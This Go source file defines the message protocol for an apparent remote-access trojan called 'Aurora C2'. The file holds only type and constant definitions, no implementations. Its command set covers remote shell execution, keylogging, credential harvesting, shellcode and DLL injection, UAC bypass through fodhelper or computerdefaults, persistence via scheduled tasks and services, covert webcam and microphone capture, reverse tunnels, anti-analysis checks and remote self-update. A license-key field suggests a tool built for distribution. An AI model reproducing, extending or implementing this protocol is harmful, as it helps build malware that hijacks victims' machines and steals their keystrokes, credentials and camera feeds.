// Package protocol defines the wire contract shared by the Aurora C2 server
// and its agents. Every WebSocket frame carries a JSON envelope; after the
// handshake each frame is sealed by pkg/secure.
package protocol

import (
	"encoding/json"
	"fmt"
)

// Envelope is the outermost message container.
type Envelope struct {
	Type    string          `json:"type"`
	ID      string          `json:"id,omitempty"`
	Payload json.RawMessage `json:"payload,omitempty"`
	TS      int64           `json:"ts,omitempty"`
}

// NewEnvelope marshals payload into an Envelope.
func NewEnvelope(typ, id string, payload any) (*Envelope, error) {
	env := &Envelope{Type: typ, ID: id}
	if payload != nil {
		raw, err := json.Marshal(payload)
		if err != nil {
			return nil, err
		}
		env.Payload = raw
	}
	return env, nil
}

// Marshal serializes the envelope.
func (e *Envelope) Marshal() ([]byte, error) { return json.Marshal(e) }

// Decode unmarshals an envelope payload into T.
func Decode[T any](raw json.RawMessage) (*T, error) {
	var v T
	if len(raw) == 0 {
		return &v, nil
	}
	if err := json.Unmarshal(raw, &v); err != nil {
		return nil, fmt.Errorf("decode payload: %w", err)
	}
	return &v, nil
}

// Packet types used in Envelope.Type.
const (
	TypeHello     = "hello"
	TypeWelcome   = "welcome"
	TypeError     = "error"
	TypeCommand   = "command"
	TypeResult    = "result"
	TypeEvent     = "event"
	TypeHeartbeat = "heartbeat"
)

// Event kinds carried inside an event envelope.
const (
	EvTransferChunk    = "transfer.chunk"
	EvTransferComplete = "transfer.complete"
	EvDisplayFrame     = "display.frame"
	EvKeylog           = "keylog"
	EvTunnelOpened     = "tunnel.opened"
	EvTunnelData       = "tunnel.data"
	EvTunnelClose      = "tunnel.close"
	EvNotice           = "notice"
)

// Command names implemented by the agent.
const (
	CmdShellExec       = "shell.exec"
	CmdFileList        = "file.list"
	CmdFileDownload    = "file.download"
	CmdFileUploadBegin = "file.upload.begin"
	CmdFileUploadChunk = "file.upload.chunk"
	CmdFileUploadEnd   = "file.upload.end"
	CmdProcessList     = "process.list"
	CmdProcessKill     = "process.kill"
	CmdScreenCapture   = "screen.capture"
	CmdDisplayStart    = "display.start"
	CmdDisplayStop     = "display.stop"
	CmdInputMouse      = "input.mouse"
	CmdInputKey        = "input.key"
	CmdInputText       = "input.text"
	CmdKeylogStart     = "keylog.start"
	CmdKeylogStop      = "keylog.stop"
	CmdClipboardGet    = "clipboard.get"
	CmdClipboardSet    = "clipboard.set"
	CmdPersistInstall  = "persist.install"
	CmdPersistRemove   = "persist.remove"
	CmdCredGather      = "cred.gather"
	CmdInjectShellcode = "inject.shellcode"
	CmdInjectDLL       = "inject.dll"
	CmdUACBypass       = "uac.bypass"
	CmdTunnelOpen      = "tunnel.open"
	CmdTunnelData      = "tunnel.data"
	CmdTunnelClose     = "tunnel.close"
	CmdAudioRecord     = "audio.record"
	CmdWebcamCapture   = "webcam.capture"
	CmdEnvCheck        = "env.check"
	CmdAgentExit       = "agent.exit"
	CmdAgentUninstall  = "agent.uninstall"
	CmdAgentUpdate     = "agent.update"
)

// Capabilities advertised by the agent in its hello message.
var Capabilities = []string{
	"shell", "file", "process", "display", "input", "keylog", "clipboard",
	"persistence", "credentials", "inject", "uac", "tunnel", "audio",
	"webcam", "envcheck", "update",
}

// ---------------------------------------------------------------- handshake

// Hello is the first (plaintext, TLS-protected) frame sent by an agent.
type Hello struct {
	AgentID      string   `json:"agentId"`
	LicenseKey   string   `json:"licenseKey"`
	Name         string   `json:"name"`
	Hostname     string   `json:"hostname"`
	Username     string   `json:"username"`
	OS           string   `json:"os"`
	Arch         string   `json:"arch"`
	Version      string   `json:"version"`
	PID          int      `json:"pid"`
	Capabilities []string `json:"capabilities"`
}

// Welcome is the first sealed frame returned by the server.
type Welcome struct {
	AgentID      string `json:"agentId"`
	HeartbeatSec int    `json:"heartbeatSec"`
	ServerTime   int64  `json:"serverTime"`
}

// ErrorMessage is a pre-handshake error frame.
type ErrorMessage struct {
	Message string `json:"message"`
}

// Heartbeat is an application-level liveness message.
type Heartbeat struct {
	TS int64 `json:"ts"`
}

// Command is the payload of a command envelope.
type Command struct {
	Type    string          `json:"type"`
	Args    json.RawMessage `json:"args,omitempty"`
	NoReply bool            `json:"noReply,omitempty"`
}

// UploadChunkSize is the chunk size used for agent uploads. Both the server
// and the agent rely on it to turn sequential chunk numbers into file offsets.
const UploadChunkSize = 256 << 10

// Result is the payload of a result envelope. Envelope.ID is the command ID.
type Result struct {
	Status string          `json:"status"` // "ok" or "error"
	Output string          `json:"output,omitempty"`
	Error  string          `json:"error,omitempty"`
	Data   json.RawMessage `json:"data,omitempty"`
}

// Event is the payload of an event envelope.
type Event struct {
	Kind string          `json:"kind"`
	Data json.RawMessage `json:"data,omitempty"`
}

// ---------------------------------------------------------------- transfers

// TransferChunk streams part of an artifact from agent to server.
type TransferChunk struct {
	TransferID string `json:"transferId"`
	Seq        int    `json:"seq"`
	Data       []byte `json:"data"`
}

// TransferComplete finalizes an artifact transfer.
type TransferComplete struct {
	TransferID string `json:"transferId"`
	Name       string `json:"name"`
	Kind       string `json:"kind"`
	Mime       string `json:"mime"`
	SHA256     string `json:"sha256"`
	Size       int64  `json:"size"`
	Err        string `json:"err,omitempty"`
}

// ---------------------------------------------------------------- display

// DisplayFrame is one JPEG frame from the live desktop stream.
type DisplayFrame struct {
	SessionID string `json:"sessionId"`
	Width     int    `json:"width"`
	Height    int    `json:"height"`
	Data      []byte `json:"data"`
	TS        int64  `json:"ts"`
}

// InputMouse describes a pointer event. X/Y are normalized to [0,1].
type InputMouse struct {
	SessionID string  `json:"sessionId"`
	X         float64 `json:"x"`
	Y         float64 `json:"y"`
	Action    string  `json:"action"` // move, down, up, click, wheel
	Button    string  `json:"button"` // left, right, middle
	Delta     int     `json:"delta,omitempty"`
}

// InputKey describes a virtual-key event.
type InputKey struct {
	SessionID string `json:"sessionId"`
	VK        int    `json:"vk"`
	Action    string `json:"action"` // down, up, press
}

// InputText types a Unicode string.
type InputText struct {
	SessionID string `json:"sessionId"`
	Text      string `json:"text"`
}

// ScreenCaptureArgs captures a single screenshot.
type ScreenCaptureArgs struct {
	Quality int `json:"quality"`
}

// DisplayStartArgs starts the live desktop stream.
type DisplayStartArgs struct {
	SessionID string `json:"sessionId"`
	FPS       int    `json:"fps"`
	Quality   int    `json:"quality"`
}

// DisplayStopArgs stops a live desktop stream.
type DisplayStopArgs struct {
	SessionID string `json:"sessionId"`
}

// ---------------------------------------------------------------- keylog

// KeyEvent is a single captured keystroke.
type KeyEvent struct {
	VK     int    `json:"vk"`
	Key    string `json:"key"`
	Text   string `json:"text,omitempty"`
	Window string `json:"window,omitempty"`
	TS     int64  `json:"ts"`
}

// KeylogBatch is buffered keystrokes flushed by the agent.
type KeylogBatch struct {
	Keys []KeyEvent `json:"keys"`
}

// ---------------------------------------------------------------- tunnels

// TunnelOpen asks the agent to dial a host:port for reverse SOCKS5.
type TunnelOpen struct {
	TunnelID string `json:"tunnelId"`
	Host     string `json:"host"`
	Port     int    `json:"port"`
}

// TunnelOpened reports the result of a dial attempt.
type TunnelOpened struct {
	TunnelID string `json:"tunnelId"`
	Err      string `json:"err,omitempty"`
}

// TunnelData carries bytes for an open tunnel.
type TunnelData struct {
	TunnelID string `json:"tunnelId"`
	Data     []byte `json:"data"`
}

// TunnelClose tears down a tunnel.
type TunnelClose struct {
	TunnelID string `json:"tunnelId"`
}

// ---------------------------------------------------------------- agent RPC

// ShellExecArgs runs a shell command. Shell is "cmd" (default) or "powershell".
type ShellExecArgs struct {
	Command    string `json:"command"`
	Shell      string `json:"shell,omitempty"`
	Cwd        string `json:"cwd,omitempty"`
	TimeoutSec int    `json:"timeoutSec,omitempty"`
}

// ShellExecData is the structured part of a shell execution result.
type ShellExecData struct {
	ExitCode int `json:"exitCode"`
}

// FileEntry describes one directory entry.
type FileEntry struct {
	Name    string `json:"name"`
	Path    string `json:"path"`
	IsDir   bool   `json:"isDir"`
	Size    int64  `json:"size"`
	ModTime int64  `json:"modTime"`
	Mode    string `json:"mode"`
}

// FileListArgs lists a directory.
type FileListArgs struct {
	Path string `json:"path"`
}

// FileListData is the structured result of file.list.
type FileListData struct {
	Path    string      `json:"path"`
	Entries []FileEntry `json:"entries"`
}

// FileDownloadArgs streams a file to the server as an artifact.
type FileDownloadArgs struct {
	Path string `json:"path"`
}

// FileUploadBegin opens an upload to the given destination path.
type FileUploadBegin struct {
	TransferID string `json:"transferId"`
	Path       string `json:"path"`
	Size       int64  `json:"size"`
	SHA256     string `json:"sha256"`
}

// FileUploadChunk carries one base64 chunk of an upload.
type FileUploadChunk struct {
	TransferID string `json:"transferId"`
	Seq        int    `json:"seq"`
	Data       []byte `json:"data"`
}

// FileUploadEnd finalizes an upload.
type FileUploadEnd struct {
	TransferID string `json:"transferId"`
}

// ProcessInfo describes one running process.
type ProcessInfo struct {
	PID     int    `json:"pid"`
	Name    string `json:"name"`
	Session string `json:"session"`
	MemKB   int64  `json:"memKb"`
}

// ProcessListData is the structured result of process.list.
type ProcessListData struct {
	Processes []ProcessInfo `json:"processes"`
}

// ProcessKillArgs terminates a process.
type ProcessKillArgs struct {
	PID int `json:"pid"`
}

// KeylogStartArgs configures the keyboard logger.
type KeylogStartArgs struct {
	IntervalMs int `json:"intervalMs,omitempty"`
}

// ClipboardSetArgs replaces the clipboard text.
type ClipboardSetArgs struct {
	Text string `json:"text"`
}

// ClipboardData is the result of clipboard.get.
type ClipboardData struct {
	Text string `json:"text"`
}

// PersistArgs names a persistence method: run, startup, schtask, service.
type PersistArgs struct {
	Method string `json:"method"`
	Name   string `json:"name,omitempty"`
}

// Credential is one recovered credential.
type Credential struct {
	Source   string `json:"source"`
	URL      string `json:"url,omitempty"`
	Username string `json:"username,omitempty"`
	Password string `json:"password,omitempty"`
	Extra    string `json:"extra,omitempty"`
}

// CredGatherData is the result of cred.gather.
type CredGatherData struct {
	Credentials []Credential `json:"credentials"`
	Warnings    []string     `json:"warnings,omitempty"`
}

// InjectShellcodeArgs runs shellcode in the current or a remote process.
type InjectShellcodeArgs struct {
	PID       int    `json:"pid"`
	Data      []byte `json:"data"`
	Technique string `json:"technique,omitempty"`
}

// InjectDLLArgs loads a DLL into a remote process.
type InjectDLLArgs struct {
	PID  int    `json:"pid"`
	Path string `json:"path"`
}

// UACBypassArgs launches Command elevated via an auto-elevating binary.
type UACBypassArgs struct {
	Method  string `json:"method"` // fodhelper, computerdefaults
	Command string `json:"command"`
}

// AudioRecordArgs records from the default capture device using MCI.
type AudioRecordArgs struct {
	DurationSec int `json:"durationSec"`
}

// WebcamCaptureArgs grabs a frame using ffmpeg/dshow when available.
type WebcamCaptureArgs struct {
	Device  int `json:"device,omitempty"`
	Quality int `json:"quality,omitempty"`
}

// EnvCheckData reports anti-analysis observations.
type EnvCheckData struct {
	Suspicious bool     `json:"suspicious"`
	Reasons    []string `json:"reasons"`
	Manufacturer string `json:"manufacturer,omitempty"`
	Model      string   `json:"model,omitempty"`
}

// UpdateArgs downloads and applies a new agent binary.
type UpdateArgs struct {
	URL    string `json:"url"`
	SHA256 string `json:"sha256"`
}
